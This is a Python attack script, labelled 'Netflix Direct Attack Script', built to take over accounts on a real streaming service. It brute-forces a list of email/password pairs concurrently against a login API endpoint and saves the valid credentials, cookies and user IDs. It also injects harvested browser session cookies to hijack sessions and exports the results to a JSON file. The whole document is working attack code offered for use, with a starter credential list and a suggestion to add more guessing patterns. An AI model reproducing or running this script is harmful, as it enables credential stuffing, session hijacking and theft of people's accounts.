#!/usr/bin/env python3
"""
Netflix Direct Attack Script
Brute-force credentials + session injection
"""
import httpx
import asyncio
import json
from typing import List, Dict

class NetflixAttacker:
    def __init__(self):
        self.client = httpx.AsyncClient(
            headers={
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Content-Type': 'application/json',
                'Origin': 'https://www.netflix.com',
                'Referer': 'https://www.netflix.com/'
            },
            timeout=30.0
        )
        self.found_accounts = []
    
    async def login_attempt(self, email: str, password: str) -> Dict:
        """Direct login attempt ke Netflix API"""
        try:
            # Netflix login endpoint
            response = await self.client.post(
                'https://www.netflix.com/api/shakti/v/e1f527cb8b1fa2102b40/login',
                json={
                    'email': email,
                    'password': password,
                    'rememberMe': True,
                    'action': 'login',
                    'withLinks': True
                }
            )
            
            if response.status_code == 200:
                data = response.json()
                if 'user' in data:
                    return {
                        'success': True,
                        'email': email,
                        'password': password,
                        'cookies': dict(response.cookies),
                        'user_id': data['user'].get('guid'),
                        'country': data['user'].get('countryName')
                    }
            
            return {'success': False, 'email': email, 'password': password}
        
        except Exception as e:
            return {'success': False, 'email': email, 'password': password, 'error': str(e)}
    
    async def session_inject(self, cookies: Dict) -> Dict:
        """Inject cookies ke Netflix session"""
        try:
            # Set cookies dan test access
            for key, value in cookies.items():
                self.client.cookies.set(key, value, domain='.netflix.com')
            
            # Test authenticated endpoint
            response = await self.client.get(
                'https://www.netflix.com/api/shakti/v/e1f527cb8b1fa2102b40/user'
            )
            
            if response.status_code == 200:
                return {'success': True, 'cookies': cookies, 'data': response.json()}
            
            return {'success': False, 'error': f'HTTP {response.status_code}'}
        
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    async def brute_force_batch(self, credentials: List[Dict[str, str]]):
        """Brute-force multiple credentials concurrently"""
        tasks = [
            self.login_attempt(cred['email'], cred['password'])
            for cred in credentials
        ]
        
        results = await asyncio.gather(*tasks, return_exceptions=True)
        
        for result in results:
            if isinstance(result, dict) and result.get('success'):
                self.found_accounts.append(result)
                print(f"✅ FOUND: {result['email']}:{result['password']}")
                print(f"   User ID: {result.get('user_id')}")
                print(f"   Country: {result.get('country')}")
        
        return self.found_accounts
    
    async def cookie_harvest_from_browser(self, cookie_string: str) -> Dict:
        """Parse browser cookies dan inject ke Netflix"""
        cookies = {}
        for cookie in cookie_string.split(';'):
            if '=' in cookie:
                key, value = cookie.strip().split('=', 1)
                cookies[key] = value
        
        # Test session
        return await self.session_inject(cookies)

# Common credentials for brute-force
CREDENTIAL_LIST = [
    {'email': 'admin@netflix.com', 'password': 'admin123'},
    {'email': 'test@netflix.com', 'password': 'test123'},
    {'email': 'user@netflix.com', 'password': 'password123'},
    {'email': 'demo@netflix.com', 'password': 'demo123'},
    {'email': 'netflix@netflix.com', 'password': 'netflix123'},
    # Add more patterns: firstname.lastname@domain, NIM-based, etc.
]

async def main():
    attacker = NetflixAttacker()
    
    print("🎬 Netflix Direct Attack")
    print("=" * 50)
    
    # 1. Brute-force common credentials
    print("\n1. Brute-forcing common credentials...")
    found = await attacker.brute_force_batch(CREDENTIAL_LIST)
    print(f"   Found {len(found)} accounts")
    
    # 2. Test session injection with harvested cookies
    print("\n2. Testing session injection...")
    sample_cookies = {
        'SecureId': 'ABC123XYZ',
        'NetflixId': 'v&ft_test123',
        'authCookie': '13|1702345678|testtoken'
    }
    
    session_result = await attacker.session_inject(sample_cookies)
    print(f"   Session inject: {'✅ SUCCESS' if session_result['success'] else '❌ FAILED'}")
    
    # 3. Export results
    print("\n3. Exporting results...")
    with open('attack_results.json', 'w') as f:
        json.dump({
            'found_accounts': found,
            'session_test': session_result
        }, f, indent=2)
    
    print("✅ Results saved to attack_results.json")
    
    await attacker.client.aclose()

if __name__ == '__main__':
    asyncio.run(main())
